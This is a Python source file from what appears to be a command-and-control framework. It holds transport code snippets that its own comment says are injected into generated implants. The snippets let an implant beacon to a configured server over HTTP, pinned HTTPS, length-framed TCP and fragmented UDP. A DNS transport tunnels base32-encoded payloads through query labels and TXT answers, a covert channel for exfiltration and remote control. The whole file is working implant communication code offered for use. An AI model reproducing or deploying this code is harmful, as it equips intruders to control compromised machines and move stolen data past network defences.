from __future__ import annotations

# Protocol-specific transport snippets injected into generated implants.
# Each snippet is self-contained and registers exactly one transport function.

HTTP_SOURCE = 'def _transport_http(outer):\n    body = json.dumps(outer).encode("utf-8")\n    scheme = "http"\n    path = str(G.get("http_path") or "/poll")\n    url = f"{scheme}://{G[\'server_host\']}:{G[\'server_port\']}{path}"\n    req = urllib.request.Request(url, data=body, headers={"Content-Type": "application/json"}, method="POST")\n    context = None\n    with urllib.request.urlopen(req, timeout=30, context=context) as response:\n        return json.loads(response.read().decode("utf-8"))\n_TRANSPORTS["http"] = _transport_http\n'

TLS_CLIENT_HELPER_SOURCE = r'''def _tls_context():
    ca = str(CONFIG.get("tls_ca_pem") or "")
    context = ssl.create_default_context(cadata=ca or None)
    context.check_hostname = True
    context.verify_mode = ssl.CERT_REQUIRED
    return context


def _tls_urlopen(req, timeout=30):
    import http.client
    context = _tls_context()
    pin = str(CONFIG.get("tls_pin_sha256") or "").strip().lower()
    if not pin:
        return urllib.request.urlopen(req, timeout=timeout, context=context)
    class _PinnedConnection(http.client.HTTPSConnection):
        def connect(self):
            super().connect()
            der = self.sock.getpeercert(binary_form=True)
            actual = hashlib.sha256(der).hexdigest().lower()
            if actual != pin:
                try:
                    self.sock.close()
                finally:
                    raise RuntimeError("TLS certificate pin mismatch")
    class _PinnedHandler(urllib.request.HTTPSHandler):
        def https_open(self, req):
            return self.do_open(_PinnedConnection, req, context=self._context)
    return urllib.request.build_opener(_PinnedHandler(context=context)).open(req, timeout=timeout)
'''

HTTPS_SOURCE = TLS_CLIENT_HELPER_SOURCE + r'''
def _transport_https(outer):
    path = str(G.get("http_path") or "/poll")
    url = "https://%s:%s%s" % (G["server_host"], G["server_port"], path)
    req = urllib.request.Request(url, data=json.dumps(outer).encode("utf-8"), headers={"Content-Type": "application/json"}, method="POST")
    with _tls_urlopen(req, timeout=30) as response:
        return json.loads(response.read().decode("utf-8"))
_TRANSPORTS["https"] = _transport_https
'''


TCP_SOURCE = 'def _transport_tcp(outer):\n    body = json.dumps(outer).encode("utf-8")\n    with socket.create_connection((G["server_host"], G["server_port"]), timeout=30) as sock:\n        sock.sendall(struct.pack(">I", len(body)) + body)\n        header = b""\n        while len(header) < 4:\n            chunk = sock.recv(4 - len(header))\n            if not chunk:\n                raise ConnectionError("connection closed")\n            header += chunk\n        length = struct.unpack(">I", header)[0]\n        data = b""\n        while len(data) < length:\n            chunk = sock.recv(length - len(data))\n            if not chunk:\n                raise ConnectionError("connection closed")\n            data += chunk\n        return json.loads(data.decode("utf-8"))\n_TRANSPORTS["tcp"] = _transport_tcp\n'

UDP_SOURCE = 'UDP_MAX_DATAGRAM = 1200\nUDP_CHUNK_BYTES = 700\nUDP_RESPONSE_TIMEOUT = 1.5\n\n\ndef _udp_fragments(raw, kind, message_id=None):\n    message_id = message_id or secrets.token_hex(12)\n    digest = hashlib.sha256(raw).hexdigest()\n    total = max(1, (len(raw) + UDP_CHUNK_BYTES - 1) // UDP_CHUNK_BYTES)\n    packets = []\n    for index in range(total):\n        chunk = raw[index * UDP_CHUNK_BYTES:(index + 1) * UDP_CHUNK_BYTES]\n        packet = {\n            "v": 1,\n            "t": kind,\n            "m": message_id,\n            "i": index,\n            "n": total,\n            "h": digest,\n            "c": f"{zlib.crc32(chunk) & 0xffffffff:08x}",\n            "d": base64.b64encode(chunk).decode("ascii"),\n        }\n        encoded = json.dumps(packet, ensure_ascii=False, separators=(",", ":")).encode("utf-8")\n        if len(encoded) > UDP_MAX_DATAGRAM:\n            raise RuntimeError(f"UDP fragment exceeds {UDP_MAX_DATAGRAM} bytes")\n        packets.append(encoded)\n    return packets\n\n\ndef _transport_udp(outer):\n    body = json.dumps(outer, ensure_ascii=False).encode("utf-8")\n    pieces = _udp_fragments(body, "req")\n    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:\n        sock.settimeout(0.25)\n        for piece in pieces:\n            sock.sendto(piece, (G["server_host"], G["server_port"]))\n        deadline = time.time() + UDP_RESPONSE_TIMEOUT\n        response_message = None\n        response_total = None\n        response_chunks = {}\n        response_digest = ""\n        while time.time() < deadline:\n            try:\n                data, _ = sock.recvfrom(65535)\n            except socket.timeout:\n                continue\n            try:\n                packet = json.loads(data.decode("utf-8"))\n            except Exception:\n                continue\n            # Compatibility with an unfragmented old response.\n            if packet.get("v") != 1:\n                if "data" in packet:\n                    return packet\n                continue\n            if packet.get("t") != "resp":\n                continue\n            message_id = str(packet.get("m", ""))\n            try:\n                index = int(packet.get("i", 0))\n                total = int(packet.get("n", 1))\n                chunk = base64.b64decode(packet.get("d", ""))\n            except Exception:\n                continue\n            if total < 1 or total > 256 or index < 0 or index >= total:\n                continue\n            if response_message is None:\n                response_message = message_id\n                response_total = total\n                response_digest = str(packet.get("h", ""))\n            if message_id != response_message or total != response_total:\n                continue\n            expected_crc = str(packet.get("c", ""))\n            actual_crc = f"{zlib.crc32(chunk) & 0xffffffff:08x}"\n            if expected_crc and expected_crc != actual_crc:\n                continue\n            response_chunks[index] = chunk\n            if len(response_chunks) == response_total:\n                raw = b"".join(response_chunks[i] for i in range(response_total))\n                if response_digest and hashlib.sha256(raw).hexdigest() != response_digest:\n                    raise RuntimeError("UDP response checksum mismatch")\n                return json.loads(raw.decode("utf-8"))\n        raise TimeoutError("UDP response timeout")\n_TRANSPORTS["udp"] = _transport_udp\n'

DNS_CLIENT_CORE = r'''def _dns_resolver_endpoint():
    configured = str(CONFIG.get("dns_resolver") or "").strip()
    port = int(CONFIG.get("dns_resolver_port") or 53)
    if configured:
        return configured, port
    try:
        with open("/etc/resolv.conf", "r", encoding="utf-8") as handle:
            for line in handle:
                parts = line.split()
                if len(parts) >= 2 and parts[0] == "nameserver":
                    return parts[1], port
    except Exception:
        pass
    return "8.8.8.8", port


def _encode_dns_name(name):
    out = b""
    for part in str(name).split("."):
        if not part:
            continue
        raw = part.encode("ascii")
        if len(raw) > 63:
            raise ValueError("DNS label too long")
        out += bytes([len(raw)]) + raw
    return out + b"\x00"


def _dns_parse_txt(response):
    if len(response) < 12:
        return []
    qdcount = struct.unpack(">H", response[4:6])[0]
    ancount = struct.unpack(">H", response[6:8])[0]
    offset = 12
    for _ in range(qdcount):
        while offset < len(response) and response[offset] != 0:
            if response[offset] & 0xC0:
                offset += 2
                break
            offset += response[offset] + 1
        else:
            offset += 1
        offset += 4
    texts = []
    for _ in range(ancount):
        if offset >= len(response):
            break
        if response[offset] & 0xC0:
            offset += 2
        else:
            while offset < len(response) and response[offset] != 0:
                offset += response[offset] + 1
            offset += 1
        if offset + 10 > len(response):
            break
        rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", response[offset:offset + 10])
        offset += 10
        rdata = response[offset:offset + rdlen]
        offset += rdlen
        if rtype != 16:
            continue
        pos = 0
        while pos < len(rdata):
            size = rdata[pos]
            pos += 1
            texts.append(rdata[pos:pos + size].decode("ascii", "ignore"))
            pos += size
    return texts


def _dns_udp_query(packet, resolver, port, timeout=5.0):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        sock.sendto(packet, (resolver, port))
        response, _ = sock.recvfrom(65535)
    if len(response) >= 4 and (struct.unpack(">H", response[2:4])[0] & 0x0200):
        with socket.create_connection((resolver, port), timeout=timeout) as tcp:
            tcp.sendall(struct.pack(">H", len(packet)) + packet)
            header = b""
            while len(header) < 2:
                part = tcp.recv(2 - len(header))
                if not part:
                    raise ConnectionError("DNS TCP response closed")
                header += part
            length = struct.unpack(">H", header)[0]
            data = b""
            while len(data) < length:
                part = tcp.recv(length - len(data))
                if not part:
                    raise ConnectionError("DNS TCP response closed")
                data += part
            response = data
    return response


def _dns_query_labels(labels, timeout=5.0):
    domain = str(CONFIG.get("dns_domain") or "").strip().strip(".")
    if not domain:
        raise RuntimeError("dns_domain is required")
    qname = ".".join([str(item) for item in labels if str(item)] + domain.split("."))
    name_wire = _encode_dns_name(qname)
    if len(name_wire) > 255:
        raise ValueError("DNS QNAME exceeds 255 bytes")
    qid = random.randint(0, 65535)
    packet = struct.pack(">HHHHH", qid, 0x0100, 1, 0, 0) + b"\x00\x00" + name_wire + struct.pack(">HH", 16, 1)
    resolver, resolver_port = _dns_resolver_endpoint()
    response = _dns_udp_query(packet, resolver, resolver_port, timeout=timeout)
    if response[:2] != struct.pack(">H", qid):
        raise RuntimeError("DNS transaction id mismatch")
    return _dns_parse_txt(response)


def _dns_query_retry(labels, timeout=5.0, attempts=3):
    last = None
    for _ in range(max(1, attempts)):
        try:
            texts = _dns_query_labels(labels, timeout=timeout)
            if texts:
                return texts
        except Exception as exc:
            last = exc
        time.sleep(0.15)
    if last:
        raise last
    raise TimeoutError("empty DNS response")


def _dns_pick_chunk_size(raw):
    domain = str(CONFIG.get("dns_domain") or "").strip().strip(".")
    if not domain:
        raise RuntimeError("dns_domain is required")
    msgid = secrets.token_hex(6)
    digest = hashlib.sha256(raw).hexdigest()[:16]
    for candidate in range(96, 7, -8):
        count = max(1, (len(raw) + candidate - 1) // candidate)
        if count > 512:
            continue
        encoded = base64.b32encode(b"x" * candidate).decode("ascii").rstrip("=")
        chunk_labels = [encoded[i:i + 63] for i in range(0, len(encoded), 63)]
        labels = ["d1", msgid, str(count), str(count - 1), digest] + chunk_labels
        if len(_encode_dns_name(".".join(labels + domain.split(".")))) <= 255:
            return msgid, digest, candidate
    raise ValueError("dns_domain leaves no room for request fragments")


def _dns_fragment_labels(msgid, total, index, digest, chunk):
    encoded = base64.b32encode(chunk).decode("ascii").rstrip("=")
    return ["d1", msgid, str(total), str(index), digest] + [encoded[i:i + 63] for i in range(0, len(encoded), 63)]


def _dns_exchange(outer):
    raw = json.dumps(outer, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    msgid, digest, chunk_bytes = _dns_pick_chunk_size(raw)
    total = max(1, (len(raw) + chunk_bytes - 1) // chunk_bytes)
    first_response = None
    for index in range(total):
        chunk = raw[index * chunk_bytes:(index + 1) * chunk_bytes]
        texts = _dns_query_retry(_dns_fragment_labels(msgid, total, index, digest, chunk), timeout=5.0, attempts=3)
        for text in texts:
            if text.startswith("E:"):
                raise RuntimeError("DNS transport error: " + text[2:])
            if text.startswith("R:"):
                first_response = text
    if first_response is None:
        for _ in range(3):
            texts = _dns_query_retry(["r1", msgid, "0"], timeout=5.0, attempts=3)
            for text in texts:
                if text.startswith("R:"):
                    first_response = text
                    break
                if text.startswith("E:"):
                    break
            if first_response is not None:
                break
            final_chunk = raw[-(chunk_bytes):]
            _dns_query_retry(_dns_fragment_labels(msgid, total, total - 1, digest, final_chunk), timeout=5.0, attempts=2)
    if first_response is None:
        raise TimeoutError("DNS response timeout")
    pieces = first_response.split(":", 3)
    if len(pieces) != 4 or pieces[0] != "R":
        raise RuntimeError("invalid DNS response header")
    count = int(pieces[1])
    index = int(pieces[2])
    if count < 1 or count > 256 or index != 0:
        raise RuntimeError("invalid DNS response chunk metadata")
    chunks = {0: pieces[3]}
    for index in range(1, count):
        texts = _dns_query_retry(["r1", msgid, str(index)], timeout=5.0, attempts=3)
        found = None
        for text in texts:
            if text.startswith("E:"):
                raise RuntimeError("DNS transport error: " + text[2:])
            if text.startswith("R:"):
                parts = text.split(":", 3)
                if len(parts) == 4 and int(parts[1]) == count and int(parts[2]) == index:
                    found = parts[3]
                    break
        if found is None:
            raise RuntimeError("missing DNS response chunk")
        chunks[index] = found
    encoded_answer = "".join(chunks[i] for i in range(count))
    decoded = base64.b32decode(encoded_answer.upper() + "=" * ((-len(encoded_answer)) % 8))
    return json.loads(decoded.decode("utf-8"))'''

DNS_SOURCE = DNS_CLIENT_CORE + r'''

def _transport_dns(outer):
    return _dns_exchange(outer)
_TRANSPORTS["dns"] = _transport_dns
'''
TRANSPORT_SOURCES = {
    "http": HTTP_SOURCE,
    "https": HTTPS_SOURCE,
    "tcp": TCP_SOURCE,
    "udp": UDP_SOURCE,
    "dns": DNS_SOURCE,
}


def get_transport_source(protocol: str) -> str:
    try:
        return TRANSPORT_SOURCES[str(protocol).lower()]
    except KeyError as exc:
        raise ValueError(f"unsupported transport protocol: {protocol}") from exc
